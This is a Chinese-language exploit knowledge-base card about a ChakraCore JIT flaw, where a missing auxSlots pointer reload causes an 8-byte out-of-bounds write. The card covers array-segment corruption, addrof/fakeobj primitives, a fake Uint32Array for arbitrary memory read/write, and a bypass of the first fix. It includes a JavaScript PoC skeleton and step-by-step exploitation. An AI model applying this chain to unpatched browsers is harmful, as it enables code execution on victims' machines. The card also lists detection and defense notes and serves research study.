---
id: binary-pwn-browser-chakracore-adjustobjtype-auxslots-oob-segment-addrof-fakeobj-arb-rw
title: ChakraCore JIT AdjustObjType 漏重载 auxSlots 指针：8 字节 OOB 写改数组段头，addrof/fakeobj + 假 Uint32Array 任意读写
type: scenario
domain: binary
path: binary/pwn/browser
technique: chakracore-adjustobjtype-reload-auxslot-oob-segment-corruption
tags:
- pwn
- browser
- chakracore
- jit
- oob-write
- auxslots
- array-segment
- addrof
- fakeobj
- arbitrary-rw
- typedarray
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: verifier-V1294
  verified_at: '2026-12-15T06:41:08+08:00'
  notes: 已对照原文全文核对（原文无本地图片）：提交 8c5332b8 引入 AdjustObjTypeReloadAuxSlotPtr、BackwardPass::InsertTypeTransition/Lowerer::LowerAdjustObjType 源码、opt(obj){obj.new_property=obj.some_existing_property;} 触发、段头 left=0x4000/length=0x10000、20 属性堆风水、addrof/fakeobj/marker 0x100001337、假 Uint64Number+parseInt 泄 vtable、假 Uint32Array memory.read64/write32/write64、第一次修复 e149067c 后 __defineGetter__ 绕过均与原文一致。原文无 CVE 与版本区间，未设 versions。未实际复现。
url: /docs/binary/pwn/browser/binary-pwn-browser-chakracore-adjustobjtype-auxslots-oob-segment-addrof-fakeobj-arb-rw/
draft: false
kb_aliases:
- ChakraCore AdjustObjType 漏洞
- AdjustObjTypeReloadAuxSlotPtr
- auxSlots 未重新加载 OOB 写
- ChakraCore 数组段损坏
- ChakraCore addrof fakeobj
- ChakraCore 假 Uint32Array 任意读写
---

## 一句话结论

ChakraCore 的 JIT 在属性类型转换时生成 `AdjustObjType`（可能需要扩容 auxSlots），是否顺便重新加载 auxSlots 指针取决于 `upwardExposedUses` 分析；当后续属性写其实还要用旧 auxSlots 指针、JIT 却判定它「不 live」时只生成 `AdjustObjType` 不重载，扩容后仍用旧指针写入，造成原 auxSlots 缓冲区之后的 8 字节 OOB 写。利用该 OOB 写把相邻 `NativeFloatArray` 新段头的第一个 QWORD（left/length）改成 `0x4000` 值，即可用段越界读升级出 addrof/fakeobj，再伪造带 vtable 的 Uint32Array 得到任意读写；第一次修复后被 `__defineGetter__` 存取器触发同一路径绕过。

## 原理

- **ChakraCore JSObject 布局**：`vfptr / type / auxSlots（属性值缓冲区指针）/ objectArray（索引属性的 JSArray）`；auxSlots 按固定档位增长（预留容量），属性数量决定容量与分配 bucket。数组用分段（segment）实现：段头 `{ uint32 left; uint32 length; uint32 size; segment* next; }`，元素内联在其后。
- **两套 type transition 指令**：2018-09 提交 `8c5332b8` 引入优化：`AdjustObjType`（改 type + 必要时增长 auxSlots）与 `AdjustObjTypeReloadAuxSlotPtr`（再重新加载 auxSlots 指针）。`BackwardPass::InsertTypeTransition` 里：若 `upwardExposedUses->Test(auxSlotPtrSym)` 为真（该指针之后还被用到），就把 opcode 改成 Reload 版；`Lowerer::LowerAdjustObjType` 在 Reload 版里额外生成一条 `mov reg, [obj + offsetof(auxSlots)]` 的重载指令。
- **缺了重载的 8 字节 OOB**：`function opt(obj){ obj.new_property = obj.some_existing_property; }`（auxSlots 已满，新增属性要扩容）中，auxSlots 指针已加载到寄存器、随后要用于属性写，但 `upwardExposedUses` 判定后面没有「属性读」用它 → 只生成 AdjustObjType。`AdjustObjType` 先把 auxSlots 缓冲区重新分配（更大、地址变了），寄存器里仍留着旧指针，随后属性写就落在**原** auxSlots 缓冲区之后的第一个 QWORD 上（8 字节 OOB 写）。
- **偏移与写入值受限**：OOB 偏移固定为旧 auxSlots 之后第一个 QWORD；写入值必须是合法 JSValue（tagged int / double）。本利用写入 tagged int 值，恰好把段头 qword 的 `left=0x4000, length=0x10000` 撑出越界范围（可读 `arr[0x4000]` 起）。
- **堆风水**：Chakra 走 Recycler 块分配器，同 bucket、大小相近的对象容易相邻；把对象属性数调成 20 使 auxSlots 满并与新建数组 segment 同 bucket。先 `arr=[1.1]; arr[0x7000]=0x200000`（让数组分段并固定 length，避免访问 OOB 索引时再建新段）；`let o=make_obj()` 放 auxSlots；`arr[0x1000]=1337.36` 新段紧跟 auxSlots；`opt(o)` 触发 OOB 写改段头；`arr[0x4000]==1337.36` 说明损坏成功（读到 marker）。
- **addrof / fakeobj**：损坏段让 `NativeFloatArray` 可越界读。addrof：`addrof_hax2=[...]; addrof_hax2[0x1337]=toLeak`，扫越界 float 找到段头 marker（2.1219982213e-314 即 0x100001337），其后元素槽就是对象指针（f2i 转数字）。fakeobj 反过来：float 数组越界写把槽写成目标地址，再从对象指针数组越界读回被当作该地址的对象（`fakeobj_hax[0x4000+20]`）。
- **任意读写**：伪造 Uint32Array：先借内联数组 a/b + 伪造 Uint64Number + `parseInt` 泄漏 vtable（让该值的字段与相邻数组 vtable 指针重叠，parseInt 把 vtable 当数字返回），`uint32_vtable = vtable + offset`；建 Type 结构（TypeIds_Uint32Array=50、ScriptContext 填 typeAddr 避免空指针），伪造对象（vtable、type、auxSlots=0、objectArray=0、length=0x1000、buffer=ArrayBuffer 地址），`fakeobj(i2f(...))` 拿到 handle → `arr[0]/arr[1]` 即 memory.read64/write32/write64。
- **绕过第一次修复**：第一次修复（提交 `e149067c...`）后普通属性赋值不再触发；改 `opt` 内先 `o.__defineGetter__("accessor",()=>{})`、再 `o.a2;`（让 auxSlots 被标 live）、最后 `o.pwn=0x4000;`（make_obj 减为 18 属性）仍能再触发同一缺重载路径。
- **前提**：ChakraCore/Edge 版本需含该 bug（2018-09 引入提交之后、两次修复之前）；利用假设攻击者已能执行任意 JS。

## 触发条件

- 目标为含该 AdjustObjType 缺 reload 缺陷的 ChakraCore 版本（2018-09 提交 `8c5332b8` 引入），且 JIT 已对目标函数优化。
- 攻击者可执行任意 JS，能控制对象属性数量与数组分段时序。
- 目标未包含该 bug 的修复（含二次修复）；原文为 patch 复现环境。
- 二次修复前仍可用 `__defineGetter__` accessor 变体触发。

## 利用步骤

1. `make_obj()`：给对象写 20 个属性（`a1..a20=0x4000`），使 auxSlots 满并在同一 bucket。
2. `opt(o){ o.pwn = o.a1; }`：对满 auxSlots 的对象新增属性，触发 AdjustObjType 缺 reload 的 OOB 写（写入值为 tagged int）。
3. `arr=[1.1]; arr[0x7000]=0x200000;` 数组分段固定 length；`let o=make_obj(); arr[0x1000]=1337.36; opt(o);` 若 `arr[0x4000]==1337.36`，段头已被改成 left=0x4000/length=0x10000。
4. 用损坏段建立 addrof：`addrof_hax2[0x1337]=toLeak`，扫 marker `2.1219982213e-314` 定位 `addrof_idx`，`f2i(addrof_hax[0x4010+addrof_idx+3])` 返回对象地址。
5. 同手法 `setup_fakeobj(addr)`：`fakeobj_hax2[0x3000]=addr` 后返回越界的 `fakeobj_hax[0x4000+20]` 得到 fakeobj。
6. 伪造 Uint32Array：泄漏 vtable（内联数组 + 假 Uint64Number + parseInt）→ `uint32_vtable = vtable + offset`；建 Type(typeId=50) 与 fakeObject(vtable/type/length/ArrayBuffer 指针)；`fakeobj(fakeObjectAddr)` 后 `arr[0]/arr[1]` 即任意读写（memory.read64/write32/write64）。
7. 绕过第一次修复：`opt` 改为 `o.__defineGetter__("accessor",()=>{}); o.a2; o.pwn=0x4000;`（make_obj 用 18 个属性）再走同链。

## PoC

```javascript
function make_obj() { let o={}; o.a1=0x4000; /* ... */ o.a20=0x4000; return o; }
function opt(o) { o.pwn = o.a1; }   // auxSlots 满时新增属性 → AdjustObjType 缺 reload 的 8 字节 OOB 写

// 段损坏检测
for (var i=0;i<1000;i++){
  arr=[1.1]; arr[0x7000]=0x200000;
  let o=make_obj();
  arr[0x1000]=1337.36;    // 新 segment 紧跟 o 的 auxSlots
  opt(o);                 // OOB 写改 segment 头: left=0x4000, length=0x10000
  if (arr[0x4000]==1337.36){ print("[+] corruption worked"); break; }
}

// addrof：marker=0x100001337 定位后读对象指针
addrof_hax2=[]; addrof_hax2[0x1337]=toLeak;
marker=2.1219982213e-314; // 0x100001337
// 扫 addrof_hax[0x4010+i]==marker → addrof_idx
// return f2i(addrof_hax[0x4010 + addrof_idx + 3]);

// fakeobj：fakeobj_hax2[0x3000]=addr 后返回 fakeobj_hax[0x4000+20]
// 假 Uint32Array（vtable 经假 Uint64Number + parseInt 泄漏）→ memory.read64/write32/write64
```

说明：以上为原文 exploited 代码的骨架节选，完整实现（setup_addrof / setup_fakeobj / 假 Uint32Array 布局 / __defineGetter__ 绕过）见原文正文代码块。

## 变体与关联

- 同引擎其它漏洞卡：[[binary-pwn-browser-chakracore-cve-2019-0567-initproto-type-confusion-dataview-rw]]（InitProto 类型混淆 → DataView 任意读写）。
- 同一原语族的通用手法（addrof/fakeobj、假 TypedArray/ArrayBuffer 任意读写）：[[binary-pwn-browser-v8-fake-array-jstypedarray-dataptr-aar-aaw]]、[[binary-pwn-browser-v8-oob-length-overwrite-bypass-elements-map-check-addrof-fakeobj]]。
- 类似 JIT 缺失 reload/副作用：与 V8 的 map transition / type confusion 类落点相通（[[binary-pwn-browser-v8-cve-2018-17463-object-create-side-effect-checkmaps-type-confusion]]）。
- 边界：目标版本已含修复、JIT 未优化目标函数、或 Recycler 布局未命中时需重排堆风水；原始 OOB 写只有 8 字节且偏移固定，靠段头才放大为越界读。

## 检测与防御

- 检测：JS 引擎进程异常崩溃（段头/长度被改、OOB 读）；可疑的密集数组段分配（`arr[0x1000]=...`/`arr[0x7000]=...` 大索引赋值）；`parseInt` 对已知非数字对象调用等异常行为；浏览器进程 exploit 行为 EDR 告警。
- 防御：及时修复/更新浏览器与 ChakraCore（覆盖两次修复提交）；开启 CFG/ACG 等缓解；不执行不可信 JS/沙箱隔离；对可疑 JS 行为做检测。
- 修复：升级到包含该 bug 两次修复的版本（引入提交 8c5332b8 之后的修复 + e149067c 后的第二修复）。
